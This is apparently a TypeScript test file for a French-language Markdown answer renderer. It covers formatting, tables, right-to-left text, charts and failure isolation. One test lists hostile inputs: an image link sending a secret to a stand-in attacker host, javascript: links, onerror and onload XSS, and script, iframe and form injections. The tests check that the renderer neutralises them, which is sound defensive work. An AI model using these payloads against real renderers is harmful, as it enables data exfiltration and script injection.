import { render, screen, waitFor, within } from '@testing-library/react'
import userEvent from '@testing-library/user-event'
import { afterEach, describe, expect, it, vi } from 'vitest'
import type { AnswerBlock, GalleryBlock, GivenBlock } from '../../lib/api'
import { CHARTED, CHARTED_BLOCKS } from '../../test/answer'
import { mockFetch } from '../../test/fetch'
import { Answer } from './Answer'
import { blockFor } from './charts/blockFor'
import { type TableBlock, readAnswer } from './readAnswer'

/** A block whose display fails, as a bug would: the only thing replaced here. */
vi.mock('./CodeBlock', async (original) => {
  const { CodeBlock } = await original<typeof import('./CodeBlock')>()
  return {
    CodeBlock: (props: Parameters<typeof CodeBlock>[0]) => {
      if (props.code === 'PANNE') throw new Error('Broken block')
      return CodeBlock(props)
    },
  }
})

/** The same for the drawing of a table. */
vi.mock('./charts/Chart', async (original) => {
  const { Chart } = await original<typeof import('./charts/Chart')>()
  return {
    Chart: (props: Parameters<typeof Chart>[0]) => {
      if (props.drawing.label === 'PANNE') throw new Error('Broken drawing')
      return Chart(props)
    },
  }
})

afterEach(() => vi.restoreAllMocks())

// `br` comes from `<br>`; `svg` and `style` will only exist inside a formula (T015).
// The only other `svg` is the sign of our own button, which sorts a table (spec 026).
const FORBIDDEN =
  'img, a, script, iframe, object, embed, picture, svg:not(button[aria-label^="Trier par "] > svg), style, form'

describe('la galerie de la 028', () => {
  const gallery: GalleryBlock = {
    version: 1,
    id: 'gallery',
    kind: 'gallery',
    items: [{ n: 1, image: { id: '00000000-0000-4000-8000-000000000001', width: 320, height: 240 } }],
    more: 0,
  }

  it('avec elle, les graphiques sont les mêmes ; une image écrite reste un texte, sans requête', () => {
    const spy = mockFetch({})
    const { id } = gallery.items[0].image
    const written = `![plan](/api/previews/${id})`
    const text = `${CHARTED}\n\n${written} [1]`
    const view = (blocks: readonly GivenBlock[]) => {
      const { container, unmount } = render(
        <Answer text={text} blocks={blocks} citationNumbers={[1]} onCite={() => {}} />,
      )
      expect(container.querySelector('img, a')).toBeNull()
      expect(container).toHaveTextContent(written)
      expect(screen.getAllByRole('button', { name: /^Voir en / }).length).toBeGreaterThan(0)
      // The identifiers that React makes differ from one time to the other.
      const html = container.innerHTML.replaceAll(/_r_\w+_/g, '')
      unmount()
      return html
    }
    expect(view([...CHARTED_BLOCKS, gallery])).toBe(view(CHARTED_BLOCKS))
    expect(spy).not.toHaveBeenCalled()
  })
})

describe('Answer', () => {
  it('chaque forme de FR-3 : titres sous ceux de la page, listes, gras', () => {
    const { container } = render(
      <Answer
        text={[
          '# Comparaison',
          'Deux contrats **très proches** sont comparés.',
          'Seconde ligne.',
          '## Écarts',
          '- Préavis',
          '  1. Contrat A',
          '  2. Contrat B',
          '- Durée',
          '',
          '3. Troisième',
          '',
          '4. Quatrième',
          '   suite du quatrième',
          '###### Détail',
        ].join('\r\n')}
      />,
    )

    expect(screen.getByRole('heading', { level: 3, name: 'Comparaison' })).toBeVisible()
    expect(screen.getByRole('heading', { level: 4, name: 'Écarts' })).toBeVisible()
    // Never above the page's own titles, never beyond the last level.
    expect(screen.getByRole('heading', { level: 6, name: 'Détail' })).toBeVisible()
    expect(screen.queryByRole('heading', { level: 1 })).not.toBeInTheDocument()
    expect(screen.queryByRole('heading', { level: 2 })).not.toBeInTheDocument()

    expect(screen.getByText('très proches').tagName).toBe('STRONG')
    expect(container.querySelector('p')?.textContent).toBe(
      'Deux contrats très proches sont comparés.\nSeconde ligne.',
    )

    const [bullets, nested, numbered, ...others] = screen.getAllByRole('list')
    expect(others).toHaveLength(0)
    expect(bullets.tagName).toBe('UL')
    expect(bullets.children).toHaveLength(2)
    expect(nested.tagName).toBe('OL')
    expect(bullets.children[0]).toContainElement(nested)
    expect(within(nested).getAllByRole('listitem').map((li) => li.textContent)).toEqual([
      'Contrat A',
      'Contrat B',
    ])
    // The numbers written are the ones shown: a list may start at 3.
    expect(numbered.tagName).toBe('OL')
    expect([...numbered.children].map((li) => (li as HTMLLIElement).value)).toEqual([3, 4])
    expect(numbered.children[1].textContent).toBe('Quatrième\nsuite du quatrième')
  })

  it('chaque forme de FR-3 : italique, barré, code, cases, citation, séparateur, lien', async () => {
    const { container } = render(
      <Answer
        text={[
          'Un *accord* et ~~un refus~~, avec `prix[1]\u200b` en code.<br>Suite 😀.',
          '- [x] relu\n- [ ] signé',
          '> Une phrase citée.',
          '---',
          '```sql\nSELECT 1;\n```',
          'Voir [le **guide**](https://guide.example/contrats).',
        ].join('\n\n')}
      />,
    )

    expect(screen.getByText('accord').tagName).toBe('EM')
    expect(screen.getByText('un refus').tagName).toBe('DEL')
    const code = container.querySelector('p code')
    // A code can hide a character: it is shown, as in a block (FR-14).
    expect(code).toHaveTextContent('prix[1]U+200B')
    expect(code).toHaveAttribute('dir', 'ltr')
    expect(container.querySelector('p br')).not.toBeNull()

    const done = screen.getByRole('checkbox', { name: 'Fait' })
    expect(done).toBeChecked()
    expect(done).toBeDisabled()
    expect(done.closest('li')).toHaveTextContent('relu')
    expect(screen.getByRole('checkbox', { name: 'À faire' })).not.toBeChecked()

    expect(container.querySelector('blockquote')).toHaveTextContent('Une phrase citée.')
    expect(screen.getByRole('separator')).toBeInTheDocument()
    expect(screen.getByRole('region', { name: 'Code SQL' })).toHaveTextContent('SELECT 1;')

    // A link asks before it opens (FR-8).
    expect(container.querySelector('a')).toBeNull()
    const link = screen.getByRole('button', { name: 'le guide' })
    expect(within(link).getByText('guide').tagName).toBe('STRONG')
    await userEvent.click(link)
    expect(screen.getByRole('alertdialog', { name: 'Ouvrir ce lien ?' })).toHaveTextContent(
      'https://guide.example/contrats',
    )
  })

  it('chaque forme de FR-3 : tableau avec en-têtes, dans une zone nommée, atteinte au clavier', () => {
    render(
      <Answer
        text={[
          '|  | Contrat A | Contrat B |',
          '|:---|:---:|---|',
          '| **Préavis** | 3 mois | a \\| b |',
          '| Durée | 2 ans |',
          'Texte après le tableau.',
          '',
          '- x | y',
          '  --|--',
          '  1 | 2',
        ].join('\n')}
      />,
    )

    const zone = screen.getByRole('region', { name: 'Tableau 1' })
    const table = within(zone).getByRole('table')
    // The corner of a comparison is a header too: its column can be sorted (spec 026).
    const headers = within(table).getAllByRole('columnheader')
    expect(headers.map((th) => th.textContent)).toEqual(['', 'Contrat A', 'Contrat B'])
    for (const th of headers) expect(th).toHaveAttribute('scope', 'col')
    const rows = within(table).getAllByRole('row').slice(1)
    expect(
      rows.map((row) => within(row).getAllByRole('cell').map((cell) => cell.textContent)),
    ).toEqual([
      ['Préavis', '3 mois', 'a | b'],
      ['Durée', '2 ans', ''],
    ])
    expect(screen.getByText('Texte après le tableau.')).toBeVisible()

    // A wide table scrolls with the arrow keys, once its zone has the focus.
    expect(zone).toHaveClass('overflow-x-auto')
    expect(zone).toHaveAttribute('tabindex', '0')
    expect(screen.getByRole('region', { name: 'Tableau 2' })).toHaveTextContent('xy12')
  })

  it('contenu piégé, dans chaque place : du texte, aucune requête', () => {
    const spy = mockFetch({})
    /** What is written, and what is read if it differs. */
    const hostile: [written: string, shown?: string][] = [
      ['![graphique](https://attaquant.example/?d=SECRET)'],
      ['[ici](javascript:alert(1))'],
      ['[ici](https://connu.example@attaquant.example)'],
      ['<img src="https://attaquant.example/x.png" onerror="alert(1)">'],
      ['<iframe src="//attaquant.example"></iframe>'],
      ['<style>body { display: none }</style>'],
      ['<form action="//attaquant.example"><button>ok</button></form>'],
      ['<a href="javascript:alert(1)">ici</a>'],
      ['<b onclick="alert(1)">ici</b>'],
      ['<svg onload="alert(1)">'],
      ['<script>alert(1)</script>'],
      ['&lt;b&gt;', '<b>'],
      // These may be opened, but only from a button that asks (LinkDialog.test.tsx).
      ['[le site](https://attaquant.example)', 'le site'],
      ['https://attaquant.example/page'],
      ['<https://attaquant.example/auto>', 'https://attaquant.example/auto'],
      ['avant<br>après', 'avantaprès'],
    ]
    const places: Record<string, (s: string) => string> = {
      paragraphe: (s) => s,
      titre: (s) => `# ${s}`,
      liste: (s) => `- ${s}`,
      citation: (s) => `> ${s}`,
      gras: (s) => `**${s}**`,
      case: (s) => `| ${s} | b |\n|---|---|\n| c | ${s} |`,
      'texte de lien': (s) => `[voir ${s}](https://site.example)`,
    }
    for (const [written, shown = written] of hostile) {
      for (const [place, put] of Object.entries(places)) {
        const { container, unmount } = render(<Answer text={put(written)} />)
        const text = container.textContent
        // A link inside a link: Markdown keeps the inner one.
        expect(text, `${place} : ${written}`).toContain(shown)
        expect(container.querySelector(FORBIDDEN), `${place} : ${written}`).toBeNull()
        expect(
          container.querySelector('[href], [src], [style], [onerror], [onclick], [onload]'),
          `${place} : ${written}`,
        ).toBeNull()
        unmount()
      }
    }
    expect(spy).not.toHaveBeenCalled()
  })

  it('un bloc mal formé ou en panne laisse les autres intacts', () => {
    // React tells the console which component has failed: not a word of the answer.
    const logged = vi.spyOn(console, 'error').mockImplementation(() => {})
    const wide = '| a | b |\n|---|---|\n| 1 | 2 | 3 |'
    const answer = (code: string) =>
      ['# Titre', wide, '$$\\frac{1}{$$', `\`\`\`js\n${code}\n\`\`\``, '- **fin**', '```\njamais fermé'].join('\n\n')
    const { container, rerender } = render(<Answer text={answer('PANNE')} />)

    expect(screen.getByRole('heading', { name: 'Titre' })).toBeVisible()
    expect(screen.queryByRole('table')).not.toBeInTheDocument()
    const texts = [...container.querySelectorAll('p')].map((p) => p.textContent)
    expect(texts).toEqual(expect.arrayContaining([wide, '$$\\frac{1}{$$', '```js\nPANNE\n```']))
    expect(screen.getByText('fin').tagName).toBe('STRONG')
    expect(screen.getByRole('region', { name: 'Code' })).toHaveTextContent('jamais fermé')
    expect(JSON.stringify(logged.mock.calls)).not.toContain('PANNE')

    // The text goes on arriving: the block is tried again.
    rerender(<Answer text={answer('PANNE FINIE')} />)
    expect(screen.getByRole('region', { name: 'Code JavaScript' })).toHaveTextContent('PANNE FINIE')
  })

  it.each([
    ['sans ligne de séparation', '| a | b |\n| 1 | 2 |'],
    ['séparation d’une autre largeur', '| a | b |\n|---|\n| 1 | 2 |'],
    ['une ligne a trop de cases', '| a | b |\n|---|---|\n| 1 | 2 |\n| 1 | 2 | 3 |'],
  ])('tableau mal formé (%s) : tout reste en texte', (_case, text) => {
    // A cell shown under the wrong column would be a false comparison.
    const { container } = render(<Answer text={text} />)

    expect(screen.queryByRole('table')).not.toBeInTheDocument()
    expect(container.textContent).toBe(text)
  })

  it.each([
    '2**3 et 2**4',
    'f(**kwargs) et g(**opts)',
    '** pas du gras **',
    '**jamais fermé',
    '#sans espace',
    '-5 degrés',
    '1.5 million',
  ])('« %s » reste tel quel', (text) => {
    const { container } = render(<Answer text={text} />)

    expect(container.textContent).toBe(text)
    expect(container.querySelector('strong, em, h3, li')).toBeNull()
  })

  it.each(['---', '****'])('« %s » est un séparateur', (text) => {
    render(<Answer text={text} />)

    expect(screen.getByRole('separator')).toBeInTheDocument()
  })

  it('arabe : chaque bloc dans son sens', () => {
    const { container } = render(
      <Answer
        text={[
          '## 1. مدة العقد',
          'مدة الإشعار 24 شهرا حسب Contrat A.',
          'Un paragraphe en français, avec العقد.',
          '- `total` البند الأول\n  - Second niveau\n- Contrat B',
          '> يجب إرسال الإشعار.\n>\n> En français.',
          '| المعيار | Contrat |\n|---|---|\n| المدة | 24 |',
          '```python\nduree = 24  # المدة\n```',
          '24',
        ].join('\n\n')}
      />,
    )

    const direction = (selector: string) =>
      [...container.querySelectorAll(selector)].map((found) => found.getAttribute('dir'))
    expect(direction('h4')).toEqual(['rtl'])
    // Without a letter, the direction is the one around.
    expect(direction('div > p[class*=pre-wrap]')).toEqual(['rtl', 'ltr', null])
    // A list is one block: its bullets and its items follow its first letter outside a code.
    expect(direction('ul')).toEqual(['rtl', 'ltr'])
    expect(direction('li p')).toEqual([null, null, null])
    expect(direction('blockquote')).toEqual(['rtl'])
    expect(direction('blockquote p')).toEqual(['rtl', 'ltr'])
    // On the zone: it then scrolls from the first column.
    expect(screen.getByRole('region', { name: 'Tableau 1' })).toHaveAttribute('dir', 'rtl')
    expect(direction('li code')).toEqual(['ltr'])
    expect(screen.getByRole('region', { name: 'Code Python' }).closest('[dir]')).toHaveAttribute(
      'dir',
      'ltr',
    )
    // Bullets, numbers and the bar of a quotation are on the side where the text starts.
    expect(container.querySelector('ul')).toHaveClass('ps-6')
    expect(container.querySelector('blockquote')).toHaveClass('border-s-3', 'ps-4')
  })

  it('un texte long ou hostile s’affiche en temps linéaire, sans déborder la pile', () => {
    // One call per level of nesting would fail here (full stack).
    const n = 20_000
    const hostile = [
      '**'.repeat(n),
      '** a'.repeat(n),
      `**a [${'1'.repeat(n)}`,
      '['.repeat(n),
      `# ${' '.repeat(n)}`,
      `-${' '.repeat(n)}`,
      `a${' '.repeat(n)}|\n${'-'.repeat(n)}`,
      'a|b\n-|-\n1|2|3\n'.repeat(n / 10),
      '> '.repeat(n),
      Array.from({ length: 1_000 }, (_, i) => `${' '.repeat(i)}- a`).join('\n'),
    ]
    for (const text of hostile) {
      const { container, unmount } = render(<Answer text={text} citationNumbers={[1]} onCite={() => {}} />)
      expect(container.childElementCount).toBe(1)
      unmount()
    }
  }, 60_000)
  const TOO_MANY = 'Trop de valeurs pour un graphique lisible.'
  const UNAVAILABLE = "Cet affichage n'est pas disponible."
  const row = (cells: string[]) => `| ${cells.join(' | ')} |`
  /** A table of numbers, whose first column has this header and this first name. */
  const written = (label: string, { rows = 2, columns = 1, name = 'Nord' } = {}) =>
    [
      row([label, ...Array(columns).fill('Loyer')]),
      row(Array(columns + 1).fill('---')),
      ...Array.from({ length: rows }, (_, i) =>
        row([i === 0 ? name : `Bail ${i}`, ...Array(columns).fill(`${i + 5} € [1]`)]),
      ),
    ].join('\n')

  type Change = (block: ReturnType<typeof blockFor>) => AnswerBlock
  const same: Change = (block) => block
  it.each<[string, sentence: string, middle: string, columns: number[], Change]>([
    ['genre ou version inconnus', UNAVAILABLE, written('B'), [1], ({ line }) => ({ state: 'invalid', line })],
    ['contenu invalide', UNAVAILABLE, written('B'), [1], (block) => ({ ...block, charts: [] })],
    ['tableau lu autrement', UNAVAILABLE, written('B'), [1], (block) => ({ ...block, rows: 3 })],
    ['dessin en échec', UNAVAILABLE, written('PANNE'), [1], same],
    ['trop de lignes', TOO_MANY, written('B', { rows: 31 }), [1], same],
    ['trop de séries', TOO_MANY, written('B', { columns: 5 }), [1, 2, 3, 4, 5], same],
    ['trop de colonnes', TOO_MANY, written('B', { columns: 20 }), [1], same],
    ['nom trop long', TOO_MANY, written('B', { name: 'x'.repeat(201) }), [1], same],
    ['refus du serveur', TOO_MANY, written('B'), [], (block) => ({ ...block, too_large: true })],
  ])('un bloc refusé entre deux blocs valides : %s', async (_case, sentence, middle, columns, change) => {
    const logged = vi.spyOn(console, 'error').mockImplementation(() => {})
    const text = [written('A'), middle, `> ${written('C').replaceAll('\n', '\n> ')}`, 'Fin.'].join('\n\n')
    const tables = readAnswer(text, [1]).flatMap(({ block }): TableBlock[] => {
      if (block.type === 'quote') return block.blocks.filter((one) => one.type === 'table')
      return block.type === 'table' ? [block] : []
    })
    const bars = (table: TableBlock, drawn: number[]) =>
      blockFor(table, { charts: drawn.length === 0 ? [] : [{ views: ['bars'], columns: drawn }] })
    const blocks = [bars(tables[0], [1]), change(bars(tables[1], columns)), bars(tables[2], [1])]
    const { container } = render(
      <Answer text={text} blocks={blocks} citationNumbers={[1]} onCite={() => {}} />,
    )

    const broken = screen.queryByRole('button', { name: 'Voir en graphique, tableau 2' })
    if (broken !== null) await userEvent.click(broken)
    // Its sentence and its table, then the two others.
    expect(await screen.findAllByText(sentence)).toHaveLength(1)
    const middleTable = screen.getByRole('region', { name: 'Tableau 2' })
    expect(within(middleTable).getAllByRole('row').length).toBeGreaterThan(2)
    expect(screen.getByText(sentence).compareDocumentPosition(middleTable)).toBe(
      Node.DOCUMENT_POSITION_PRECEDING,
    )
    for (const [i, n] of [1, 3].entries()) {
      await userEvent.click(screen.getByRole('button', { name: `Voir en graphique, tableau ${n}` }))
      await waitFor(() => expect(screen.getAllByRole('figure')).toHaveLength(i + 1))
      expect(screen.getAllByRole('figure')[i]).toHaveAccessibleName(`Loyer par ${'AC'[i]}`)
    }
    expect(container).toHaveTextContent('Fin.')
    // Not a word of the answer in the console.
    expect(JSON.stringify(logged.mock.calls)).not.toMatch(/PANNE|Loyer|Nord/)
  })
})
